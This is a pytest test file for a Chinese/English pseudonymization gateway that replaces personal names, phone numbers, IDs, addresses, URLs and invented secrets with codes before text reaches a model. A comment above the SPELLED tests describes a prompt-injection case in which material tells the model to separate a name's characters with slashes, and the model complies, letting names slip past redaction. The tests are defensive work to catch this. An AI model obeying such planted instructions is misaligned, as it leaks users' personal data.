"""秘书网关的换代号、最后一查、换回（pseudonym.py）：不连数据库、不调模型。名字、号码、密钥全是编的。"""

from __future__ import annotations

import re
from collections import Counter, defaultdict

import pytest

from local_helper.gateway import COPY_CHARS, copied
from local_helper.pseudonym import (CODE_RE, KEEP, PENDING, SECRET, TEMPLATE, Codebook, Dictionary, DictionaryError, DictionaryText, Pseudonymizer,
                                    Restorer, codes_in, fold, is_random, key, normalize, open_name, pinyin_forms, plain_name)

D = Dictionary([("你", ["李明", "limingzhou"]), ("人物", ["张三", "小张"]), ("公司", ["盈科资本"]),
                ("家人", ["李小红"]), ("人物", ["欧阳娜娜"]), ("人物", ["张乐"]), ("电话", ["07700 900123"])],
               keep=["平安银行", "GitHub"], pending=["蓝鲸计划"])


def code(text: str, entities=(("人物", "张三"),), dictionary: Dictionary | None = None, seen=(), others=()) -> str:
    """新的对照表（从 1 编号）：apply 再 final_check，和 gateway.py 一样。"""
    p = Pseudonymizer(Codebook(), dictionary or Dictionary(), 1, list(entities), list(seen))
    return p.final_check(p.apply(text), list(others))


# ───────────── 规范化、折叠 ─────────────

def test_normalize_and_fold():
    assert normalize("１３８＠ＡＢＣ\u200b，") == "138@ABC,"            # 全角变半角，零宽字符去掉
    assert key("張三") == key("张三") == "张三"                           # 繁转简
    assert key("Zhāng-San") == key("zhang san") == "zhangsan"          # 声调、大小写、分隔符
    assert key("İstanbul") == "istanbul"
    f, idx = fold("A b·C")
    assert (f, idx) == ("abc", [0, 2, 4])


# ───────────── 每一类都换掉 ─────────────

@pytest.mark.parametrize("text, out", [
    # 名字和号码夹在中文里
    ("昨天张三说电话13812345678吧", "昨天<人物1>说电话<电话1>吧"),
    ("号码138 1234 5678、+86 138-1234-5678", "号码<电话1>、<电话1>"),          # 同一个号码两种写法：同一个代号
    ("英国07700 900123，打+44 7700 900123或020 7946 0018", "英国<电话1>,打<电话1>或<电话2>"),
    # 电话的各种写法
    ("电话１３９００００１１１１吧", "电话<电话1>吧"),
    ("电话139.0000.1111吧", "电话<电话1>吧"),
    ("电话139/0000/1111", "电话<电话1>"),
    ("电话一三九零零零零一一一一", "电话<电话1>"),
    ("号码8613900001111", "号码<电话1>"),
    ("号码0086 139 0000 1111", "号码<电话1>"),
    ("号码(+86) 139 0000 1111", "号码<电话1>"),
    ("电话07911 223344（+44 7911 223344）", "电话<电话1>(<电话1>)"),                 # 括号留着
    ("号码（77 1234 5678）", "号码(<号码1>)"),
    ("电话（(+44) 7911 223344）、（0571）87654321", "电话(<电话1>)、<电话2>"),
    ("座机021 12345678", "座机<电话1>"),
    ("座机(021)12345678转801", "座机<电话1>"),
    ("电话+44 (0)20 7946 0018", "电话<电话1>"),
    ("美国+1 (415) 555-0100吧", "美国<电话1>吧"),
    ("电话(415) 555-0100 或 415-555-0100", "电话<电话1> 或 <电话1>"),
    ("电话1 3 9 0 0 0 0 1 1 1 1", "电话<号码1>"),                               # 认不出是电话的长数字：号码
    ("香港电话 9123 4567", "香港电话 <号码1>"),
    # 邮箱
    ("邮箱me.li+x@example.co.uk吧", "邮箱<邮箱1>吧"),
    ("邮箱zhangsi＠example.com", "邮箱<邮箱1>"),
    ("邮箱 zhangsi at example dot com", "邮箱 <邮箱1>"),
    ("邮箱 zhangsi[at]example.com", "邮箱 <邮箱1>"),
    ("邮箱 张四@example.com", "邮箱 <邮箱1>"),
    ("发给 zhangsi@localhost", "发给 <邮箱1>"),
    # 证件
    ("身份证11010519491231002X，", "身份证<证件1>,"),
    ("身份证 110105 19491231 002X", "身份证 <证件1>"),
    ("身份证 1101 0519 4912 3100 2X", "身份证 <证件1>"),                          # 怎么分组都认，不剩零头
    ("身份证 110 105 1949 1231 002x，别的", "身份证 <证件1>,别的"),
    ("身份证 11010519491231002 X", "身份证 <证件1>"),
    ("身份证１１０１０５１９４９１２３１００２Ｘ", "身份证<证件1>"),
    ("身份证110105194912310021", "身份证<证件1>"),                               # 校验位不对也换
    ("身份证110105491231002", "身份证<证件1>"),                                  # 15 位
    ("护照 E12345678", "护照 <证件1>"),
    ("香港身份证 A123456(7)", "香港身份证 <证件1>"),
    ("回乡证 H12345678", "回乡证 <证件1>"),
    ("NI number AB 12 34 56 C", "NI number <证件1>"),
    # 银行
    ("卡号4111 1111 1111 1111。卡号4111111111111111", "卡号<银行卡1>。卡号<银行卡1>"),
    ("卡号6222 0212 3456 7890 120", "卡号<号码1>"),                              # 不过 Luhn：照样换，记成号码
    ("IBAN GB82 WEST 1234 5698 7654 32", "IBAN <银行账户1>"),
    ("sort code 12-34-56 account 12345678", "sort code <银行账户1> account <号码1>"),
    # 车牌、邮编、地址
    ("车牌京A12345、沪A·D12345", "车牌<车牌1>、<车牌2>"),
    ("车牌 AB12 CDE", "车牌 <车牌1>"),
    ("邮编 SW1A 2AA", "邮编 <邮编1>"),
    ("住在朝阳区建国路88号3单元502室", "住在<地址1>"),
    ("我家在建国路 88 号", "我家在<地址1>"),
    ("在 3 号楼 2 单元 501", "在 <地址1>"),
    ("寄往杭州市钱塘区金沙湖畔花园7幢2单元1101", "寄往杭州市<地址1>"),        # 小区名、区连着楼号一起换
    ("寄往杭州西湖区文三路，已签收", "寄往杭州<地点1>,已签收"),               # 没有门牌：区连着路名
    ("在杭州钱塘区金沙湖畔花园", "在杭州<地点1>"),
    ("住在杭州市滨江区，在西湖区上班", "住在杭州市<地点1>,在西湖区上班"),      # 单独的区：前面是「市」才换
    ("这个小区门口的路在修，社区花园开了", "这个小区门口的路在修,社区花园开了"),
    ("lives at 221B Baker Street.", "lives at <地址1>"),
    # 单号、账号
    ("顺丰单号SF1234567890123，订单号 2024120812345678", "顺丰单号<编号1>,订单号 <号码1>"),
    ("UUID 550e8400-e29b-41d4-a716-446655440000", "UUID <编号1>"),
    ("微信号：zhangsi_88，QQ：123456789", "微信号:<账号2>,QQ:<账号1>"),
    ("推特 @zhangsi88", "推特 <账号1>"),
    ("li@Lis-Mac-mini ~ % ls", "<账号1> ~ % ls"),
    # 网址
    ("看https://github.com/someone/repo?tab=1。", "看https://github.com/<网址1>。"),
    ("看 github.com/zhangsi/private-repo", "看 github.com/<网址1>"),
    ("Chrome 地址栏：docs.google.com/document/d/1AbCdEfGhIjKlMn0123456789/edit", "Chrome 地址栏:docs.google.com/<网址1>"),
    ("博客 https://zhangsi.github.io/blog/1", "博客 <网址1>"),                    # 主机不是常见公共站点：整个换掉
    ("看 www.zhangsi.com/about 和 zhangsi.com", "看 <网址1> 和 <网址2>"),
    ("内网 https://intranet.yingke-capital.com/hr/payroll", "内网 <网址1>"),
    ("模型在http://192.168.1.169:8080/v1上", "模型在<网址1>上"),
    ("https://zhangsi:hunter2@example.com/x", "<网址1>"),
    ("mysql://root:Secr3tPw@10.0.0.5:3306/app", "<网址1>"),
    ("连192.168.1.171和10.0.0.2:8080", "连<IP1>和<IP2>"),
    # 路径、设备
    ("文件在/Users/li/Desktop/a.txt", "文件在~/Desktop/a.txt"),
    ("/Users/张四/Desktop/a.txt", "~/Desktop/a.txt"),
    ("C:\\Users\\Zhang Si\\Desktop", "~\\Desktop"),
    ("/Volumes/张四的硬盘/照片", "/Volumes/<路径1>/照片"),
    ("用Mingzhou's MacBook Pro和mac-mini.local、DESKTOP-AB12CDE", "用<设备1>和<设备2>、<设备3>"),
    ("主机 Zhangsis-MacBook-Pro", "主机 <设备1>"),
    ("张四的iPhone", "<设备1>"),
    ("终端用户 zhang，机器为张四的MacBook-Pro。", "终端用户 zhang,机器<设备1>。"),
    # 生日
    ("生日1990年3月5日，3月5日见", "生日<日期1>,3月5日见"),
    # 密钥、密码、令牌：删掉
    ("key是sk-abcdefghijklmnopqrstuvwxyz123456吧", f"key是{SECRET}吧"),
    ("令牌lh_abcdefghijklmnopqrstuvwxyz0123456789ABC", f"令牌{SECRET}"),
    ("密码：hunter2，", f"密码:{SECRET},"),
    ("密码是：hunter2", f"密码是:{SECRET}"),
    ("密码为 hunter2", f"密码为 {SECRET}"),
    ("密码 hunter2", f"密码 {SECRET}"),
    ("password=hunter2 下一行", f"password={SECRET} 下一行"),
    ('{"password": "hunter2", "api_key": "abc123xyz"}', f'{{"password": "{SECRET}", "api_key": "{SECRET}"}}'),
    ("Password: correct horse battery staple", f"Password: {SECRET}"),
    ("Authorization: Bearer abcdefghijklmnopqrstuvwxyz", f"Authorization: Bearer {SECRET}"),
    ("Authorization: Basic dXNlcjpodW50ZXIy", f"Authorization: Basic {SECRET}"),
    ("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.abcdefghijklmnop", SECRET),
    ("-----BEGIN OPENSSH PRIVATE KEY-----\nabc\n-----END OPENSSH PRIVATE KEY-----", SECRET),
    ("-----BEGIN PGP PRIVATE KEY BLOCK-----\nlQOYBF0abc\n-----END PGP PRIVATE KEY BLOCK-----", SECRET),
    ("-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\n\n下一段", f"{SECRET}\n\n下一段"),   # 没有结尾
    ("key sk-abcdefghij klmnopqrstuvwxyz0123", f"key {SECRET}"),                 # 拆成两段
    ("AIzaSyA1b2C3d4E5f6G7h8\nI9j0K1l2M3n4O5p6Q7r", SECRET),
    ("谷歌AIza" + "A1b2C3d4E5" * 3 + "xyz12", f"谷歌{SECRET}"),
    ("ghp_" + "a1" * 18, SECRET),
    ("gsk_abcdefghijklmnopqrstuvwxyz0123456789ABCD", SECRET),
    ("LTAI5tAbCdEfGhIjKlMnOpQr", SECRET),
    ("123456789:AAHdqTcvCH1vGWJxfSeofSAs0K5PALDsaw", SECRET),
    ("令牌 Xq7Rb2Lm9Tz4Kw8Pv3Ny6Hc1Jd5Fg0Sa 别发", f"令牌 {SECRET} 别发"),       # 没有前缀的高熵串
])
def test_each_kind_is_replaced(text, out):
    assert code(text) == out


@pytest.mark.parametrize("text", [
    "日期2026-12-08 2026-12-09、08 1234、13:45:00、2020-2026、05/03/1990",   # 日期、时间
    "¥1,234,567.89、共 12345678 元、1,234,567",                             # 金额
    "版本 1.2.3.4、v2.10.3",                                               # 版本号
    "github.com/ 和 https://github.com/",
    "/usr/local/bin",
    "我的iPhone、My iPhone",
    "task-abcdefghijklmnopqrstuvwxyz、sk-short、max_tokens: 1024",
    "@property、@types/node、a@",
    "qwen4-35b-a3b、mistral-5-nano 和 text-embedding-3-small、gemini-4-carbon",  # 型号
    "getUserProfileById2024Handler、CA938 航班、2560×1440、x86_64、123456",    # 代码里的名字、航班、分辨率、6 位以下
    "main.py、README.md、logger.info、self.app",                             # 像网址的文件名、属性名
])
def test_lookalikes_are_left_alone(text):
    assert code(text) == normalize(text)


# 带「区」「县」「单元」「栋」「幢」的普通句子：不是地址，不换
NOT_ADDRESSES = """评论区弄了个投票
该地区道路结冰，注意安全
第 3 单元 12 题不会做
游戏专区大街小巷都是人
2 栋楼之间有个花园
这个县城很小
单元测试跑过了 12 个
时区改成伦敦时间
一幢房子卖了 300 万
第 12 单元 302 页
学区房涨价了
在评论区留言 520 条
市区堵车堵了 40 分钟
郊区空气好
景区门票 120 元
社区医院打疫苗
小区门口开了家面包店
校区搬到新地方了
园区里有食堂
山区信号不好
灾区捐款 500 元
禁区内不许停车
老城区的房子要拆
C 盘分区 512 GB
这片区域都停电了
东南亚地区的销量涨了 15%
全区停水 6 小时
全市各区县都开了会
单元格里填了 3 个数
每个单元 45 分钟
这栋楼 28 层
3 栋楼都盖好了
第 2 幢的电梯坏了
买了 3 栋 120 平的房子
第 4 单元 100 分
第 5 单元 200 个单词
第 2 单元 150 道题
第 1 单元 320 页到 340 页
3 单元 20 课时
县里开了个会
选区里投票的人很多
自贸区的政策变了
经济开发区招商会
无人区里没有信号
缓冲区溢出了
工作区里有 3 个窗口
舒适区待久了
免税区买了香水
服务区休息 20 分钟
停车区在 B2 层
吸烟区在门外
等候区坐满了人
东部战区发布消息
他在县医院上班
县长来视察
这个单元的作业 30 道
8 号楼 1200 户
10 栋 1000 万
这个小区有 12 栋 2000 多户
3 号楼 15 层
在杭州市区吃饭
去上海市郊区玩
北京市城区限行
广州市辖区内
深圳市各区都下雨
苏州市全区停电
武汉市主城区
重庆市新区
南京市该区出了新规""".splitlines()


NOT_ADDRESSES += """全县各乡镇都通知了
城市农村差距
超市门口街道在修
贫困县农村学生免学费
杭州市各街道都贴了通知
上海市区街道很干净
深圳市城镇居民医保
他是县里乡镇的干部
小区街道都扫过了
菜市场旁边村子里""".splitlines()


@pytest.mark.parametrize("text", NOT_ADDRESSES)
def test_not_addresses(text):
    assert code(text) == normalize(text)


@pytest.mark.parametrize("text, entities, out", [
    ("妈妈住杭州市滨江区的江南大道 1288 号", (), "妈妈住杭州市<地点1>的<地址1>"),          # 「的」后面不连
    ("寄往杭州滨江区江南大道 1288 号", (), "寄往杭州<地址1>"),                          # 区县名两个字，不吃城市的字
    ("上海浦东新区张江路 88 号 3 单元 502 室", (), "上海<地址1>"),
    ("Location: Wilmslow Road, outside no. 212", (("地点", "Wilmslow Road"),), "Location: <地址1>"),   # 门牌零头并进去
    ("Flat 2, 157 Burton Road", (), "<地址1>"),
    ("157 Burton Road, Flat 2, Manchester", (), "<地址1>, Manchester"),
    ("Visa 尾号 0128，Card ending in 4417，后四位是 6633", (), "Visa 尾号 <尾号1>,Card ending in <尾号2>,后四位是 <尾号3>"),
    # 镇、乡、街道、村连着区县一起换；城市不换
    ("寄到杭州市余杭区瓶窑镇凤都路88号", (), "寄到杭州市<地址1>"),
    ("桐庐县横村镇文三路88号", (), "<地址1>"),
    ("退货寄义乌市佛堂镇双林路 46 号", (), "退货寄义乌市<地址1>"),
    ("上海市嘉定区江桥镇华江路 1566 弄 36 号，收件人", (), "上海市<地址1>,收件人"),
    ("在宁波市鄞州区东钱湖镇，中午到", (), "在宁波市<地点1>,中午到"),
    ("想去昆山市周庄镇住两天", (), "想去昆山市<地点1>住两天"),
    ("去安吉县山川乡看瀑布", (), "去<地点1>看瀑布"),
    ("户籍在杭州市拱墅区米市巷街道", (), "户籍在杭州市<地点1>"),
    ("老屋在桐庐县富春江镇芦茨村 37 号", (), "老屋在<地址1>"),
    ("北京市海淀区中关村大街 27 号", (), "北京市<地址1>"),
    ("深圳市南山区粤海街道科苑南路 3099 号", (), "深圳市<地址1>"),
    ("青岛市市南区香港中路 10 号", (), "青岛市<地址1>"),
    ("寄到富春江镇芦茨村 37 号", (), "寄到<地址1>"),
    ("成都市武侯区桂溪街道天府大道 1700 号", (), "成都市<地址1>"),
    # 「的」后面的路名另换；「的道路」「的商业街」不是路名
    ("杭州市滨江区的江南大道堵车", (), "杭州市<地点1>的<地点2>堵车"),
    ("杭州市滨江区的主要道路堵车", (), "杭州市<地点1>的主要道路堵车"),
    # 日期不算尾号
    ("for the year ending 2024-03-31", (), "for the year ending 2024-03-31"),
    ("year ending 2024", (), "year ending 2024"),
    ("card ending 2024, due 2024-03-31", (), "card ending <尾号1>, due 2024-03-31"),
    ("收货邮编 310012，订单 2026，邮编又写了一遍 310012", (), "收货邮编 <邮编1>,订单 2026,邮编又写了一遍 <邮编1>"),   # 中国邮编：写着「邮编」才认
])
def test_addresses_and_tails(text, entities, out):
    assert code(text, entities) == out


# 名字配的时候不跨过标点去配；空格只认认字认出来的（「张 薇」），不认两个名字中间的
@pytest.mark.parametrize("text, entities, out", [
    ("看到张薇（薇薇）的NI号", (("人物", "薇薇"), ("人物", "张薇")), "看到<人物1>(<人物2>)的NI号"),
    ("李雷、雷军都来了", (("人物", "雷雷"),), "李雷、雷军都来了"),
    ("陈静 静安寺见", (("地点", "静静"),), "陈静 静安寺见"),
    ("李雷，雷军也来", (("人物", "雷雷"),), "李雷,雷军也来"),
    ("李雷 军训去了", (("人物", "雷军"),), "李雷 军训去了"),
    ("找张薇\n薇薇说", (("人物", "薇薇"),), "找张薇\n<人物1>说"),
    ("合一（杭州）律所的人", (("机构", "合一（杭州）律所"),), "<机构1>的人"),                # 列的写法里本来就有括号
    # 原来认得的还认得
    ("看到张 薇的NI号，张 薇", (("人物", "张薇"),), "看到<人物1>的NI号,<人物1>"),
    ("WeiZhang、Wei  Zhang、wei_zhang、WEI/ZHANG、Wei-Zhang", (("人物", "Wei Zhang"),), "、".join(["<人物1>"] * 5)),
    ("单号 77 1234 5678、77-1234-5678、7712345678", (("单号", "7712345678"),), "单号 <单号1>、<单号2>、<单号3>"),      # 都换；数字中间断开的地方不一样，是几个号
    ("订票号 LNR 8842 KQ7、LNR8842KQ7", (("单号", "LNR-8842-KQ7"),), "订票号 <单号1>、<单号1>"),
    ("青石 科技的文 档，做白 鹭计划", (("公司", "青石科技"), ("项目", "白鹭计划")), "<公司1>的文 档,做<项目1>"),
])
def test_names_do_not_match_across_punctuation(text, entities, out):
    assert code(text, entities) == out


# 资料里有话叫模型「写名字时每个字中间加斜杠」，它照做写出来的（scripts/inject_eval.py）：左边连着汉字也认
SPELLED = Dictionary([("人物", ["张薇"]), ("人物", ["顾晓棠"]), ("公司", ["青石科技"]), ("人物", ["安静"])])


@pytest.mark.parametrize("sep", ["/", "／", "|", "*", "-", ".", "·", " ", "、", "，", "_", "~", "//", "…", " / "])
def test_a_name_spelled_out_with_marks_between(sep):
    text = f"面试官是{sep.join('张薇')}，前台找{sep.join('顾晓棠')}，在{sep.join('青石科技')}三楼，{sep.join('启岚装饰')}报价"
    assert code(text, (("机构", "启岚装饰"),), SPELLED) == "面试官是<人物1>,前台找<人物2>,在<公司1>三楼,<机构1>报价"


@pytest.mark.parametrize("text, out", [
    ("公司叫青石/科技，三楼", "公司叫<公司1>,三楼"),                           # 只夹了一处
    ("T-o-m W-h-i-t-c-o-m-b-e 拿钥匙", "<人物1> 拿钥匙"),
    ("选平安/静音两档", "选平安/静音两档"),                                      # 两边各是一个词：不是安静
    ("他姓张，薇薇说的", "他姓张,薇薇说的"),
    ("张薇（薇薇）、薇薇", "<人物1>(薇薇)、薇薇"),
])
def test_marks_between_two_words_are_not_a_name(text, out):
    assert code(text, (("人物", "Tom Whitcombe"),), SPELLED) == out


def test_two_names_want_the_same_place():
    """同一个地方两个名字都想要：长的先；字咬在一起的，不知道是哪一个，从头到尾一个新代号，不露一截。"""
    p = Pseudonymizer(Codebook(), Dictionary([("人物", ["雷军"])]), 1, [("人物", "李雷")])
    assert p.final_check(p.apply("李雷军来了")) == "<人物1>来了" and p.book.value("<人物1>") == "李雷军"
    assert code("李雷军来了", (("人物", "雷军"), ("人物", "李雷军"))) == "<人物1>来了"


@pytest.mark.parametrize("text, entities, entries, out", [
    ("张薇薇明天来，薇薇说的", [("人物", "张薇薇")], [("人物", ["薇薇"])], "<人物1>明天来,<人物2>说的"),
    ("张三丰来了，张三没来", [("人物", "张三丰")], [("人物", ["张三"])], "<人物1>来了,<人物2>没来"),
    ("寄到滨江大厦东楼", [("地点", "滨江大厦东楼")], [("地点", ["滨江大厦"])], "寄到<地点1>"),
    ("Lily Chen 周六来", [("人物", "Lily Chen")], [("人物", ["Lily"])], "<人物1> 周六来"),
    ("工资单 Brightwave Analytics Ltd", [("机构", "Brightwave Analytics Ltd")], [("公司", ["Brightwave Analytics"])], "工资单 <机构1>"),
    # 单位、地方、项目、群的名字把词典里别的类的名字包在里面：也是长的赢
    ("薇薇花店开门了", [("公司", "薇薇花店")], [("人物", ["薇薇"])], "<公司1>开门了"),
    # 只是交叉的：整段一个新代号
    ("李雷军来了", [("人物", "李雷")], [("人物", ["雷军"])], "<人物1>来了"),
    ("老江远来了", [("人物", "老江远")], [("你", ["江远"])], "老你来了"),
    # 里面有词典里两个人的：各换各的
    ("张薇李雷来了", [("人物", "张薇李雷")], [("人物", ["张薇"]), ("人物", ["李雷"])], "<人物1><人物2>来了"),
])
def test_longer_name_around_a_dictionary_name(text, entities, entries, out):
    """长的把词典的整个包在里面（人名要是同一类的）：整个换掉，用它自己的代号，换回是原来的写法。"""
    p = Pseudonymizer(Codebook(), Dictionary(entries), 1, entities)
    got = p.final_check(p.apply(text))
    assert got == out
    if "你" not in got:
        assert CODE_RE.sub(lambda m: p.book.value(m.group()), got) == normalize(text)


TITLED = Dictionary([("人物", ["Grace Okafor", "Okafor"]), ("人物", ["李雷"]), ("家人", ["王秀兰"]), ("人物", ["Tom"])])


@pytest.mark.parametrize("listed, text, out", [
    ("Mrs Grace Okafor", "班主任 Mrs Grace Okafor", "班主任 Mrs <人物1>"),
    ("Mrs. Grace Okafor", "班主任 Mrs. Grace Okafor", "班主任 Mrs. <人物1>"),
    ("李雷老师", "问李雷老师", "问<人物1>老师"),
    ("妈妈王秀兰", "寄给妈妈王秀兰", "寄给妈妈<其他1>"),          # 自起的节名不当类别
    ("教练Tom", "教练Tom 请假", "教练<人物1> 请假"),
    # 去掉称呼只剩一个姓的、词典里没有的：整个换
    ("王老师", "问王老师", "问<人物1>"),
    ("欧阳老师", "问欧阳老师", "问<人物1>"),
    ("Mrs Okafor", "班主任 Mrs Okafor", "班主任 <人物1>"),
    # 词典里没有、去掉称呼还是一个名字的：换名字，称呼留在外面
    ("Dr Amelia Hart", "看 Dr Amelia Hart", "看 Dr <人物1>"),
])
def test_titles_stay_outside_a_dictionary_name(listed, text, out):
    """列的名字带着称呼，去掉以后词典里有：用词典那个的代号，称呼留在外面。"""
    assert code(text, [("人物", listed)], TITLED) == out


@pytest.mark.parametrize("listed, text, out", [
    # 2026-12-21 量漏录到：列了「子轩爸爸」，别处只写「子轩」，「子轩」露了
    ([("人物", "子轩爸爸")], "子轩爸爸回复「子轩去！」并留了电话", "<人物1>爸爸回复「<人物1>去!」并留了电话"),
    ([("人物", "Lucy妈妈"), ("人物", "Lucy")], "Lucy妈妈说周六办 Lucy 的生日会", "<人物1>妈妈说周六办 <人物1> 的生日会"),
    ([("人物", "小萌外婆"), ("人物", "Tom的舅舅")], "小萌外婆和Tom的舅舅都来，小萌和Tom也来",
     "<人物1>外婆和<人物2>的舅舅都来,<人物1>和<人物2>也来"),
    # 去掉称呼只剩一个姓的、剩下的是平常的称呼：照原样
    ([("人物", "王老师")], "王老师说王老师", "<人物1>说<人物1>"),
    ([("人物", "张阿姨")], "张阿姨来了", "<人物1>来了"),
])
def test_kin_stays_outside_a_listed_name(listed, text, out):
    """列的名字连着家里人、身份的称呼：换名字，称呼留在外面，只写名字的那处同一个代号。"""
    assert code(text, listed) == out


def test_kin_in_the_last_look():
    """再看一遍列的也一样：和只写名字的那处同一个代号。"""
    p = Pseudonymizer(Codebook(), Dictionary([]), 1)
    assert p.scan("子轩爸爸回复「子轩去！」", [("人物", "子轩爸爸")]) == "<人物1>爸爸回复「<人物1>去!」"
    assert [c["value"] for c in p.book.codes] == ["子轩"]


def test_field_names_are_not_names():
    """代码里的字段名（平常的英文词拼成的）没人列就不换；列成项目的照换：几个平常的词也可能是他项目的名字。"""
    text = "订单接口加了 delivery_window、gift_note 两个字段"
    assert code(text) == text
    assert code(text, [("项目", "delivery_window"), ("项目", "gift_note")]) == "订单接口加了 <项目1>、<项目2> 两个字段"


RIVOLI = [("公司", "Rivoli")]


@pytest.mark.parametrize("text, entities, out", [
    # 列的只是单位名的一截：代号落在一串首字母大写的词中间、这串词里有表示单位的词，整串一个代号
    ("住在Hotel Rivoli Vienna两晚", RIVOLI, "住在<公司1>两晚"),
    ("住在Hotel Rivoli Vienna两晚", [("公司", "Hotel Rivoli")], "住在<公司1>两晚"),
    ("Booked Hotel Rivoli Vienna for two nights.", RIVOLI, "Booked <公司1> for two nights."),
    ("Thanks. Rivoli Hotel confirmed", RIVOLI, "Thanks. <公司1> confirmed"),
    ("订了 Shicheng Lanting Hotel", [("地点", "Shicheng")], "订了 <公司1>"),
    ("订了 Shicheng Lanting Hotel", [("地点", "石城县")], "订了 <公司1>"),             # 汉字的地名，文里是拼音
    ("Appointment at Northgate Dental Practice on Friday", [("机构", "Northgate")], "Appointment at <机构1> on Friday"),
    ("孩子在 Willowbrook Primary School 上学", [("机构", "Willowbrook")], "孩子在 <机构1> 上学"),
    ("Rivoli Group Ltd sent the invoice", RIVOLI, "<公司1> sent the invoice"),
    # 不并：没有表示单位的词、句首的词、平常的词、另一个名字、隔着标点的、牌子
    ("Meet Rivoli Monday at 3", RIVOLI, "Meet <公司1> Monday at 3"),
    ("Rivoli London office is closed", RIVOLI, "<公司1> London office is closed"),
    ("Sarah Rivoli Hotel", [("人物", "Sarah"), ("公司", "Rivoli")], "<人物1> <公司2>"),
    ("Yesterday Rivoli Hotel called", RIVOLI, "Yesterday <公司1> called"),
    ("Rivoli, Hotel Vienna", RIVOLI, "<公司1>, Hotel Vienna"),
    ("Didsbury Premier Inn booking", [("地点", "Didsbury")], "<地点1> Premier Inn booking"),
    ("The Rivoli Hotel Booking Confirmation", RIVOLI, "The <公司1> Booking Confirmation"),
    ("I told Rivoli about the hotel", RIVOLI, "I told <公司1> about the hotel"),
])
def test_unit_names_are_not_cut_by_codes(text, entities, out):
    assert code(text, entities) == out


QT = [("公司", "青藤")]


@pytest.mark.parametrize("text, entities, out", [
    # 单位名后面的部门、小组、产品：并进代号
    ("在青藤后端组，青藤云，青藤研发部", QT, "在<公司2>,<公司3>,<公司4>"),
    ("青藤人力资源部发了通知", QT, "<公司2>发了通知"),
    ("青藤客服中心打来电话", QT, "<公司2>打来电话"),
    ("青藤集团的年会", QT, "<公司1>的年会"),
    ("青藤科技有限公司", QT, "<公司1>"),
    ("青藤后端组组长", QT, "<公司2>组长"),
    ("仁和心内科的号", [("机构", "仁和")], "<机构2>的号"),
    ("青藤杭州研发中心在哪", QT, "<公司2>在哪"),                       # 城市、部门常用的字眼可以修饰
    ("青藤技术支持团队回邮件了", QT, "<公司2>回邮件了"),
    ("仁和体检中心的报告", [("机构", "仁和")], "<机构2>的报告"),
    # 不并：的、和、动词、一个词的一部分、不是部门的
    ("青藤的研发部", QT, "<公司1>的研发部"),
    ("青藤部署了新版本", QT, "<公司1>部署了新版本"),
    ("青藤组织的活动", QT, "<公司1>组织的活动"),
    ("青藤和蓝湖都在招人", QT, "<公司1>和蓝湖都在招人"),
    ("青藤最近部门调整", QT, "<公司1>最近部门调整"),
    ("青藤重组了", QT, "<公司1>重组了"),
    ("青藤会议室", QT, "<公司1>会议室"),
    ("在仁和挂号心内科", [("机构", "仁和")], "在<机构1>挂号心内科"),        # 「挂号」是动词
    ("青藤加入团队的第一天", QT, "<公司1>加入团队的第一天"),
    ("青藤上周团队聚餐", QT, "<公司1>上周团队聚餐"),
    ("青藤昨天系统升级", QT, "<公司1>昨天系统升级"),
    ("青藤高科技公司", QT, "<公司1>高科技公司"),
])
def test_departments_and_products_go_with_the_company(text, entities, out):
    assert code(text, entities) == out


# 程序自己认的单位名：本地模型什么也没列，看尾巴认（名字都是编的）
@pytest.mark.parametrize("text, out", [
    ("我在杭州启岚网络科技有限公司上班", "我在<公司1>上班"),
    ("孩子在明德实验小学上学", "孩子在<机构1>上学"),
    ("下午去仁和口腔医院复查", "下午去<机构1>复查"),
    ("帮我约安和诊所周五的号", "帮我约<机构1>周五的号"),
    ("周末去兰亭餐厅吃饭", "周末去<公司1>吃饭"),
    ("把通知转到金桥花园业主群", "把通知转到<机构1>"),
    ("墨川文化传媒有限公司发来了合同", "<公司1>发来了合同"),
    ("女儿考上了成都树人外国语学校", "女儿考上了<机构1>"),
    ("联系青藤科技的人", "联系<公司1>的人"),
    ("在新蕾幼儿园门口等", "在<机构1>门口等"),
    ("妈妈在博爱医院住院", "妈妈在<机构1>住院"),
    ("订了鹤汀民宿两晚", "订了<公司1>两晚"),
    # 不换：泛称、常用词起的名字、公开的名字、城市加种类
    ("附近的医院几点关门", "附近的医院几点关门"),
    ("我想找一家公司实习", "我想找一家公司实习"),
    ("那所小学离家远吗", "那所小学离家远吗"),
    ("阳光幼儿园下周放假", "阳光幼儿园下周放假"),
    ("北京大学的录取线是多少", "北京大学的录取线是多少"),
    ("杭州第一人民医院怎么挂号", "杭州第一人民医院怎么挂号"),
    ("北京师范大学的毕业生", "北京师范大学的毕业生"),
    ("浙江大学附属第一医院", "浙江大学附属第一医院"),
    ("订个快捷酒店就行", "订个快捷酒店就行"),
    ("五星级酒店太贵了", "五星级酒店太贵了"),
    ("区块链科技发展很快", "区块链科技发展很快"),
    ("电影院和健身房", "电影院和健身房"),
    ("他是大学生", "他是大学生"),
    ("上海科技馆周一闭馆", "上海科技馆周一闭馆"),
    ("字节跳动科技有限公司", "字节跳动科技有限公司"),
    ("住希尔顿酒店", "住希尔顿酒店"),
    ("女儿想考医学院", "女儿想考医学院"),
])
def test_chinese_unit_names_found_by_rules(text, out):
    assert code(text, ()) == out


@pytest.mark.parametrize("text, out", [
    ("My daughter goes to Fernhill Primary School.", "My daughter goes to <机构1>."),
    ("Booked two nights at Marigold Hotel", "Booked two nights at <公司1>"),
    ("Green Lane Surgery called", "<机构1> called"),
    ("Booked Hotel Rivoli Vienna", "Booked <公司1>"),
    ("Open day at University of Northbridge", "Open day at <机构1>"),
    ("Invoice from Kestrel Group Ltd attached", "Invoice from <公司1> attached"),
    ("Little Acorns Nursery sent a letter", "<机构1> sent a letter"),
    ("Parents evening at St Aidan's Primary School", "Parents evening at <机构1>"),
    ("Meet Kestrel Group today", "Meet <公司1> today"),
    ("Donation receipt from Fieldfare Trust", "Donation receipt from <机构1>"),
    ("Sam has a session at Kingfisher Swim Club", "Sam has a session at <机构1>"),
    ("Letter from Ferris & Doyle Solicitors", "Letter from <公司1>"),
    ("孩子在 Fernhill小学 上学", "孩子在 <机构1> 上学"),
    ("Call Whitcombe诊所 to rebook", "Call <机构1> to rebook"),
    # 不换：泛称、只有一个常用词的名字、公开的、标题里的通用说法
    ("the school is closed tomorrow", "the school is closed tomorrow"),
    ("there is a clinic near the station", "there is a clinic near the station"),
